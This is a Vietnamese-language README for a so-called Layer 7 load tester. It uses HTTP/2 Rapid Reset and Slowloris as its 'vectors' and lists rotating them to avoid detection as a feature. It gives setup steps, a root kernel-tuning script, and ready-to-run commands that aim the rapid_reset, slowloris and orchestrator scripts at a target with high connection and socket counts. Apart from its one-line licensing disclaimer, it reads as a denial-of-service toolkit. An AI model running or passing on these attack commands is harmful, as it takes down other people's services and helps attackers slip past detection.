# L7 Load Tester (1Gbps optimized)

Công cụ kiểm thử tải Layer 7 cho môi trường bạn sở hữu hoặc được cấp phép.
Tối ưu cho card mạng 1Gbps: ưu tiên "request trên mỗi byte" thay vì băng thông.

## Vector
- HTTP/2 Rapid Reset (chính)
- Slowloris (hỗ trợ, chiếm giữ kết nối)
- Luân chuyển vector để tránh bị nhận diện

## Cài đặt
```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt


Tinh chỉnh kernel (chạy với quyền root)
bash
sudo bash scripts/tune_kernel.sh
Sử dụng
bash
# Rapid Reset
python3 rapid_reset.py --target https://example.com --connections 50 --streams 100 --duration 60

# Slowloris
python3 slowloris.py --target example.com --port 443 --sockets 500 --duration 120

# Orchestrator (luân chuyển vector)
python3 orchestrator.py --config config.yaml